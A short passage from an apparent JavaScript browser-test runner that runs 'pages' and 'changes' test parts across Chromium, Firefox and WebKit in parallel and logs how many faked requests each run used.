  console.log(`${name} ${part}: ok (${requests.length} faked requests)`);
  }
}

// PART=pages or PART=changes runs half, so the two can run side by side.
for (const part of (process.env.PART || "pages,changes").split(",")) {
  await Promise.all((process.env.BROWSERS || "chromium,firefox,webkit").split(",").map((name) => run(name, part)));
}
